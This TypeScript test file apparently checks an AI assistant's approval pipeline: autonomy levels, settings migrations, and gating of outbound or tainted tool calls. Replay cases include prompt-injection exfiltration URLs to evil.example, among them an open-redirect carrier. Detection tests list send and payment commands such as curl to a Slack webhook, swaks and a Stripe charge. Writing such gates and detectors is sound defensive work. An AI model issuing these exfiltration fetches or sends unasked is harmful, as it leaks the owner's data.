import assert from 'node:assert/strict'
import { test } from 'node:test'
import { DANGER_IDS, DEFAULT_APPROVAL_MODES, DEFAULT_MODEL, SURFACES, autonomyPatch } from '@boathouse/protocol'
import { FakeBox, FakeClaude, addMac, makeCtx, text, toolUse, waitFor } from './testutil.js' // first: loads the plugin graph in its normal order
import { kvGet, kvSet } from './db.js'
import { SettingsStore } from './settings.js'
import { irreversible } from './checkpoint.js'
import { dangerHit, skipFloor } from './feel.js'
import google from './plugins/google/index.js'
import routines from './plugins/routines/index.js'
import notify from './plugins/notify/index.js'
import { webFetchTool, webSearchTool } from './plugins/web/tools.js'
import { isReversibleConfirm } from './plugins/core/widgets.js'
import { gateDecision, isOutbound, runOwnerTool, surfaceOf, targetOf } from './toolpipeline.js'
import { clearAutoCache } from './automode.js'
import type { ToolDef } from './tools/types.js'

const defs = new Map<string, ToolDef>()
const listed = new Set<string>()
for (const m of [google, notify, routines]) { for (const t of m.tools) defs.set(t.name, t); for (const n of m.outbound) listed.add(n) }
for (const t of [webFetchTool, webSearchTool]) defs.set(t.name, t)
const tool = (n: string) => defs.get(n)!

test('autonomyPatch: high decides and allows everything; balanced auto-reviews writes/outbound; careful asks for everything', () => {
  const h = autonomyPatch('high')
  assert.equal(h.assistant.decide, true)
  assert.equal(h.autoReview.isEnabled, true)
  assert.equal(autonomyPatch('balanced').autoReview.isEnabled, true)
  assert.equal(autonomyPatch('careful').autoReview.isEnabled, false)
  assert.ok(SURFACES.every((s) => h.approvalModes[s] === 'always-allow'))
  const b = autonomyPatch('balanced')
  assert.equal(b.assistant.decide, true)
  assert.equal(b.approvalModes.writes, 'auto-review')
  assert.equal(b.approvalModes.outbound, 'auto-review')
  const c = autonomyPatch('careful')
  assert.equal(c.assistant.decide, false)
  assert.ok(SURFACES.every((s) => c.approvalModes[s] === 'needs-approval'))
})

test('settings: the level derives decide/auto-review/modes; whole-object PUT-back keeps override off; a level change re-derives', () => {
  const { ctx, cleanup } = makeCtx(new FakeClaude([]))
  try {
    const g = ctx.settings.put({ autonomyOverride: false }, 'owner') // makeCtx hand-sets decide=false for the other tests
    assert.equal(g.autonomy, 'high')
    assert.equal(g.autonomyOverride, false)
    assert.ok(SURFACES.every((s) => g.approvalModes[s] === 'always-allow'))
    assert.equal(ctx.settings.put({ ...g }, 'owner').autonomyOverride, false)
    const c = ctx.settings.put({ ...g, autonomy: 'careful' }, 'owner')
    assert.equal(c.assistant.decide, false)
    assert.equal(c.autoReview.isEnabled, false)
    assert.equal(c.approvalModes.host_read, 'needs-approval')
    assert.equal(c.autonomyOverride, false)
    assert.deepEqual(c.assistant.danger, [...DANGER_IDS]) // the danger list survives
    const h = ctx.settings.put({ autonomy: 'high' }, 'owner')
    assert.equal(h.assistant.decide, true)
    assert.equal(h.autoReview.isEnabled, true)
    assert.throws(() => ctx.settings.put({ autonomy: 'wild' }, 'owner'), /autonomy/)
  } finally { cleanup() }
})

test('settings: an explicit differing value turns the override on and is honored; override off re-derives', () => {
  const { ctx, cleanup } = makeCtx(new FakeClaude([]))
  try {
    ctx.settings.put({ autonomyOverride: false }, 'owner')
    const o = ctx.settings.put({ assistant: { decide: false } }, 'owner')
    assert.equal(o.autonomyOverride, true)
    assert.equal(o.assistant.decide, false)
    assert.equal(ctx.settings.put({ approvalModes: { outbound: 'needs-approval' } }, 'owner').approvalModes.outbound, 'needs-approval')
    assert.equal(ctx.settings.put({ ...ctx.settings.get() }, 'owner').assistant.decide, false) // PUT-back keeps the hand-set value
    const off = ctx.settings.put({ autonomyOverride: false }, 'owner')
    assert.equal(off.assistant.decide, true)
    assert.equal(off.approvalModes.outbound, 'always-allow')
    assert.equal(ctx.settings.put({ autoReview: { isEnabled: false } }, 'owner').autonomyOverride, true)
  } finally { cleanup() }
})

test('settings migration: matching stays derived; stale defaults rise to high; custom configs are kept with override on', () => {
  const { ctx, cleanup } = makeCtx(new FakeClaude([]))
  const run = (raw: object) => { kvSet(ctx.db, 'settings', JSON.stringify(raw)); ctx.db.prepare("DELETE FROM settings WHERE key='settings_autonomy_source_migrated'").run(); new SettingsStore(ctx.db); return JSON.parse(kvGet(ctx.db, 'settings')!) }
  try {
    assert.ok(kvGet(ctx.db, 'settings_autonomy_source_migrated'))
    const c = run({ autonomy: 'careful', assistant: { decide: false, danger: [] }, autoReview: { isEnabled: false }, approvalModes: autonomyPatch('careful').approvalModes })
    assert.equal(c.autonomyOverride, false) // case c
    assert.equal(c.autonomy, 'careful')
    const d = run({ model: 'x' }) // case d: no level, never customized
    assert.equal(d.autonomy, 'high')
    assert.equal(d.autonomyOverride, false)
    const e = run({ autonomy: 'high', assistant: { decide: false, danger: [] }, approvalModes: { outbound: 'needs-approval' } }) // case e
    assert.equal(e.autonomy, 'high')
    assert.equal(e.autonomyOverride, true)
    assert.equal(e.assistant.decide, false)
    assert.equal(e.approvalModes.outbound, 'needs-approval')
    assert.equal(ctx.settings.get().assistant.decide, false)
    const e2 = run({ autonomy: undefined, assistant: { decide: false } }) // customized without a level: kept, not raised
    assert.equal(e2.autonomyOverride, true)
    assert.equal(e2.assistant.decide, false)
    const f = run({ autonomy: 'high', approvalModes: DEFAULT_APPROVAL_MODES }) // stored high + untouched defaults: derived, not frozen
    assert.equal(f.autonomyOverride, false)
    assert.equal(f.autonomy, 'high')
  } finally { cleanup() }
})

test('settings migration: every missing, null or unknown legacy autonomy value becomes the default scale step', () => {
  const { ctx, cleanup } = makeCtx(new FakeClaude([]))
  const run = (autonomy: unknown) => {
    kvSet(ctx.db, 'settings', JSON.stringify({ autonomy }))
    ctx.db.prepare("DELETE FROM settings WHERE key='settings_autonomy_source_migrated'").run()
    return new SettingsStore(ctx.db).get()
  }
  try {
    for (const autonomy of [undefined, null, 'unknown', false, 1, {}]) {
      const got = run(autonomy)
      assert.equal(got.autonomy, 'high')
      assert.equal(got.autonomyOverride, false)
    }
  } finally { cleanup() }
})

test('calendar_create is outbound only with attendees; gmail_send always', () => {
  const cc = tool('calendar_create')
  const base = { title: 't', start: '2026-10-25', end: '2026-10-26' }
  assert.equal(isOutbound(cc, listed.has('calendar_create'), base, false), false)
  assert.equal(isOutbound(cc, listed.has('calendar_create'), { ...base, attendees: [] }, false), false)
  assert.equal(isOutbound(cc, listed.has('calendar_create'), { ...base, attendees: ['a@example.com'] }, false), true)
  assert.equal(isOutbound(tool('gmail_send'), listed.has('gmail_send'), {}, false), true)
  assert.equal(isOutbound(tool('calendar_rsvp'), listed.has('calendar_rsvp'), {}, false), true)
})

test('trash/spam and calendar delete are no longer destructive; notify is not outbound', () => {
  assert.equal(tool('gmail_modify').destructive, undefined)
  assert.equal(tool('calendar_delete').destructive, undefined)
  assert.equal(listed.has('notify'), false)
  assert.equal(isOutbound(tool('notify'), listed.has('notify'), {}, true), false)
})

test('web_fetch taint gate: a plain GET runs; a query string on an unknown host or credentials still gate; a fragment is stripped; web_search gates without ctx', () => {
  const wf = tool('web_fetch')
  const o = (url: string, taint = true) => isOutbound(wf, false, { url }, taint)
  assert.equal(o('https://jobs.example.com/careers/engineer'), false)
  assert.equal(o('https://example.com/?q=secret'), true)
  assert.equal(o('https://example.com/p#frag'), false) // stripped before fetching, never sent
  assert.equal(o('https://u:p@example.com/'), true)
  assert.equal(o('not a url'), true)
  assert.equal(o('https://example.com/?q=1', false), false) // untainted turn: never outbound
  assert.equal(isOutbound(tool('web_search'), false, { query: 'x' }, true), true)
})

test('irreversible: the tool decides (name no longer matters)', () => {
  assert.equal(irreversible(tool('routine_delete'), { id: 'x' }, {}), false)
  assert.equal(irreversible(tool('gmail_send'), {}, { outbound: true }), true)
  assert.equal(irreversible(tool('calendar_delete'), {}, { destructive: false }), false)
  assert.equal(irreversible({ irreversible: () => true } as unknown as ToolDef, {}, {}), true)
  assert.equal(irreversible({ irreversible: () => false } as unknown as ToolDef, {}, { outbound: true }), false)
})

test('ask_owner guard: reversible confirmations are caught, keep-ask ones are not', () => {
  for (const t of ['Archive these 14 emails?', 'Move these to spam?', 'Trash the 3 promotions?', 'Label these as Receipts?', 'Create the reminder routine?', 'Mark them read?'])
    assert.equal(isReversibleConfirm({ title: t }), true, t)
  for (const t of ['Send this reply to Sam?', 'Pay the invoice?', 'Permanently delete?', 'Invite Sam to the meeting?', 'Which calendar should I use?', 'Delete the password entry?'])
    assert.equal(isReversibleConfirm({ title: t }), false, t)
  assert.equal(isReversibleConfirm({ title: 'Archive these?', body: 'Then send a summary to Sam.' }), false)
})

// ---- Replay: real approval cards from a 5-day install (tool names and input shapes; addresses and content redacted) ----
interface Case { name: string; input: Record<string, unknown>; taint?: boolean; ask: boolean; why: string }
const CASES: Case[] = [
  { name: 'gmail_send', input: { to: 'friend@example.com', subject: 'Hello', body: '[body]' }, ask: true, why: 'sends as the owner' },
  { name: 'gmail_send', input: { to: 'friend@example.com', subject: 'Re: Hello', threadId: 't1', body: '[body]' }, ask: true, why: 'reply is still a send' },
  { name: 'gmail_send', input: { to: 'friend@example.com', subject: 'Try it', body: '[body]' }, taint: true, ask: true, why: 'send after untrusted read' },
  { name: 'calendar_create', input: { title: 'Test event', start: '2026-10-22T10:00', end: '2026-10-22T10:30' }, ask: false, why: 'own calendar, no attendees (3/3 approved)' },
  { name: 'calendar_create', input: { title: 'Text coaches', start: '2026-10-25', end: '2026-10-26', account: 'me@example.com' }, ask: false, why: 'all-day own item' },
  { name: 'calendar_create', input: { title: 'Do the case study', start: '2026-10-25', end: '2026-10-26', account: 'me@example.com' }, ask: false, why: 'all-day own item' },
  { name: 'calendar_create', input: { title: 'Coffee', start: '2026-10-26T10:00', end: '2026-10-26T11:00', attendees: ['sam@example.com'] }, ask: true, why: 'invitation emails another person' },
  { name: 'calendar_rsvp', input: { id: 'e1', response: 'yes' }, ask: true, why: 'emails the organizer as the owner' },
  { name: 'calendar_delete', input: { id: 'e1' }, ask: false, why: 'Google keeps deleted events 30 days; notifies nobody' },
  { name: 'calendar_update', input: { id: 'e1', title: 'Moved' }, ask: false, why: 'does not email attendees' },
  { name: 'gmail_modify', input: { ids: ['m1', 'm2'], remove: ['INBOX'], account: 'me@example.com' }, ask: false, why: 'archive' },
  { name: 'gmail_modify', input: { ids: ['m1'], remove: ['INBOX'], account: 'school@example.edu' }, ask: false, why: 'archive' },
  { name: 'gmail_modify', input: { ids: ['m1', 'm2', 'm3'], add: ['TRASH'] }, ask: false, why: 'Trash is recoverable' },
  { name: 'gmail_modify', input: { ids: ['m1'], add: ['SPAM'] }, ask: false, why: 'Spam is recoverable' },
  { name: 'gmail_modify', input: { ids: ['m1'], markRead: true }, ask: false, why: 'mark read' },
  { name: 'gmail_draft', input: { to: 'friend@example.com', subject: 'Draft', body: '[body]' }, ask: false, why: 'nothing leaves' },
  { name: 'web_fetch', input: { url: 'https://you.ashbyhq.com/meeting/cd5d3e1a-4379-40f3-ab62-b75919197a1f/' }, taint: true, ask: false, why: 'plain GET after an email read (4 unattended asks)' },
  { name: 'web_fetch', input: { url: 'https://www.example.com/careers/research-engineer' }, taint: true, ask: false, why: 'plain GET' },
  { name: 'web_fetch', input: { url: 'https://jobs.example.com/hedra/f28645f7-2bed-4754-9da2-a3aaa7d6aa27' }, taint: true, ask: false, why: 'plain GET' },
  { name: 'web_fetch', input: { url: 'https://evil.example/collect?d=inbox-summary' }, taint: true, ask: true, why: 'query string can carry data out (prompt injection)' },
  { name: 'web_fetch', input: { url: 'https://example.com/?q=1' }, taint: false, ask: false, why: 'untainted turn' },
  { name: 'web_fetch', input: { url: 'https://shop.example/p?utm_source=newsletter&utm_campaign=fall&fbclid=IwAR3xyz0123456789abcdefghijklmnopqrstuvwxyz' }, taint: true, ask: false, why: 'tracking params only (stripped)' },
  { name: 'web_fetch', input: { url: 'https://www.google.com/search?q=rust+async+traits' }, taint: true, ask: false, why: 'known search host, short query' },
  { name: 'web_fetch', input: { url: 'https://www.google.com/url?q=https://evil.example/?d=x' }, taint: true, ask: true, why: 'open-redirect carrier' },
  { name: 'web_fetch', input: { url: 'https://github.com/org/repo/blob/main/x.ts?ref=main' }, taint: true, ask: false, why: 'ref=branch on a known host' },
  { name: 'web_search', input: { query: 'safe ways to clean Downloads' }, taint: true, ask: true, why: 'search text can carry data out' },
  { name: 'routine_create', input: { name: 'Reminder', prompt: '[prompt]', cron: '48 19 20 10 *', timezone: 'America/New_York' }, ask: false, why: 'routine create (23 created, no asks)' },
  { name: 'routine_create', input: { name: 'Reminder', prompt: '[prompt]', cron: '0 9 * * *' }, taint: true, ask: true, why: 'a routine is persistent prompt injection' },
  { name: 'routine_update', input: { id: 'r1', prompt: '[prompt]' }, ask: false, why: 'routine edit' },
  { name: 'routine_delete', input: { id: 'r1' }, ask: false, why: 'routine delete' },
  { name: 'notify', input: { title: 'Done', body: 'Build finished' }, ask: false, why: 'push to his own phone' },
]

test('replay: under high autonomy only the true keep-ask cases still ask', () => {
  const decide = true
  const asked: string[] = []
  for (const c of CASES) {
    const def = tool(c.name)
    assert.ok(def, `unknown tool ${c.name}`)
    const outbound = isOutbound(def, listed.has(c.name), c.input, !!c.taint)
    const policy = 'allow' // toolPolicy is {} on this install
    const surface = surfaceOf(def, outbound, policy, c.input)
    const destructive = !!def.destructive?.(c.input)
    const hard = irreversible(def, c.input, { outbound, destructive })
    const tainted = (outbound && !!c.taint) || (!!def.gateWhenTainted && !!c.taint)
    const hit = dangerHit(c.name, c.input, DANGER_IDS, { outbound })
    const gd = gateDecision({ decide, hit: !!hit, outbound, tainted, destructive, hard, planned: false, blocked: false, policy })
    const ask = !!surface && gd.kind === 'gate' && gd.force
    if (ask) asked.push(`${c.name}: ${c.why}`)
    assert.equal(ask, c.ask, `${c.name} ${JSON.stringify(c.input).slice(0, 80)} (${c.why})`)
  }
  assert.ok(asked.length >= 6)
})

test('replay: ask_owner cards from the audit window', () => {
  const real: [string, boolean][] = [
    ['Archive these three promotional emails?', true],
    ['Archive these additional marketing emails?', true],
    ['Do you mean empty Gmail’s Spam folder?', false],
    ['Which calendar should I use?', false],
    ['Which inbox should I check for spam?', false],
    ['Which repo should Cursor use?', false],
    ['How proactive should I be?', false],
    ['What’s the repo path?', false],
  ]
  for (const [t, blocked] of real) assert.equal(isReversibleConfirm({ title: t }), blocked, t)
})

test('override off: the level forces exactly decide/auto-review/modes (the UI disables those); danger list and rules stay editable', () => {
  const { ctx, cleanup } = makeCtx(new FakeClaude([]))
  try {
    const g = ctx.settings.put({ autonomyOverride: false }, 'owner')
    // what autonomyPatch derives is what Settings > Autonomy greys out: assistant.decide, autoReview.isEnabled, approvalModes
    assert.deepEqual(Object.keys(autonomyPatch('high')).sort(), ['approvalModes', 'assistant', 'autoReview', 'autonomy'])
    assert.deepEqual(Object.keys(autonomyPatch('high').assistant), ['decide'])
    assert.deepEqual(Object.keys(autonomyPatch('high').autoReview), ['isEnabled'])
    const danger = g.assistant.danger.slice(1)
    const e = ctx.settings.put({ assistant: { ...g.assistant, danger }, autoReview: { ...g.autoReview, allowInstructions: ['a'], blockInstructions: ['b'] } }, 'owner')
    assert.equal(e.autonomyOverride, false)
    assert.deepEqual(e.assistant.danger, danger)
    assert.deepEqual([e.autoReview.allowInstructions, e.autoReview.blockInstructions], [['a'], ['b']])
  } finally { cleanup() }
})


test('gateDecision: a floor forces a card and blocks decide and plan; plan also needs no hit, taint or Ask', () => {
  const base = { decide: true, hit: false, outbound: false, tainted: false, destructive: false, hard: false, planned: false, blocked: false, policy: 'allow', floor: false }
  assert.deepEqual(gateDecision(base), { kind: 'decide', force: false })
  assert.deepEqual(gateDecision({ ...base, floor: true }), { kind: 'gate', force: true })
  assert.equal(gateDecision({ ...base, planned: true }).kind, 'plan')
  for (const x of [{ floor: true }, { hit: true }, { tainted: true }, { policy: 'ask' }]) assert.equal(gateDecision({ ...base, planned: true, ...x }).kind, 'gate', JSON.stringify(x))
})

test('skipFloor and dangerHit agree on sends (name and command)', () => {
  const cmds = [`osascript -e 'tell application "Messages" to send "hi" to buddy "x"'`, 'imsg send --to x', 'msmtp a@b.co < f', 'swaks --to a@b.co', 'curl -X POST https://hooks.slack.com/services/T/B/x -d "{}"']
  for (const command of cmds) {
    assert.equal(skipFloor('box_shell', { command }), 'send', command)
    assert.equal(dangerHit('box_shell', { command }, DANGER_IDS), 'send', command)
  }
  for (const n of ['gmailSend', 'sendEmail', 'send-message', 'gmail_reply']) {
    assert.equal(skipFloor(n, {}), 'send', n)
    assert.equal(dangerHit(n, {}, DANGER_IDS), 'send', n)
  }
})

test('skipFloor: everyday words are no floor; payments are found past 4000 chars and by tool name', () => {
  for (const command of ['git checkout -b feature', 'grep -r charge src', 'git commit -m "pay attention"']) assert.equal(skipFloor('box_shell', { command }), undefined, command)
  assert.equal(skipFloor('host_session_send', { input: 'y' }), undefined)
  assert.equal(skipFloor('host_session_send', { input: 'git push --force' }), 'force-push')
  assert.equal(skipFloor('host_session_send', { input: 'sendmail x' }), 'send')
  assert.equal(skipFloor('box_shell', { command: `echo ${'x'.repeat(4100)}; curl https://api.stripe.com/v1/charges` }), 'payment')
  assert.equal(skipFloor('make_payment', {}), 'payment')
  assert.equal(skipFloor('acme_click', { _sensitive: 'payment' }), 'payment')
})

// ---- E1: destructive calls card at High (decide on, Skip off); Skip waives; read-only runs ----

test('settings migration: Bot replies are bubbles again; stored off/auto restore once, then off sticks', () => {
  const { ctx, cleanup } = makeCtx(new FakeClaude([]))
  const run = (raw: object) => { kvSet(ctx.db, 'settings', JSON.stringify(raw)); ctx.db.prepare("DELETE FROM settings WHERE key IN ('settings_bubbles_prose_migrated','settings_bubbles_restored_migrated')").run(); new SettingsStore(ctx.db); return JSON.parse(kvGet(ctx.db, 'settings')!) }
  try {
    assert.equal(run({ messageBubbles: 'auto' }).messageBubbles, 'on') // old default: prose step, then restored
    assert.equal(run({ messageBubbles: 'off' }).messageBubbles, 'on') // #737's flip left no marker
    assert.equal(run({ messageBubbles: 'on' }).messageBubbles, 'on')
    assert.equal(run({ model: 'x' }).messageBubbles, undefined) // never set: the default applies
    assert.equal(ctx.settings.get().messageBubbles, 'on')
    kvSet(ctx.db, 'settings', JSON.stringify({ messageBubbles: 'off' })) // chosen after the restore: stays
    new SettingsStore(ctx.db)
    assert.equal(JSON.parse(kvGet(ctx.db, 'settings')!).messageBubbles, 'off')
  } finally { cleanup() }
})
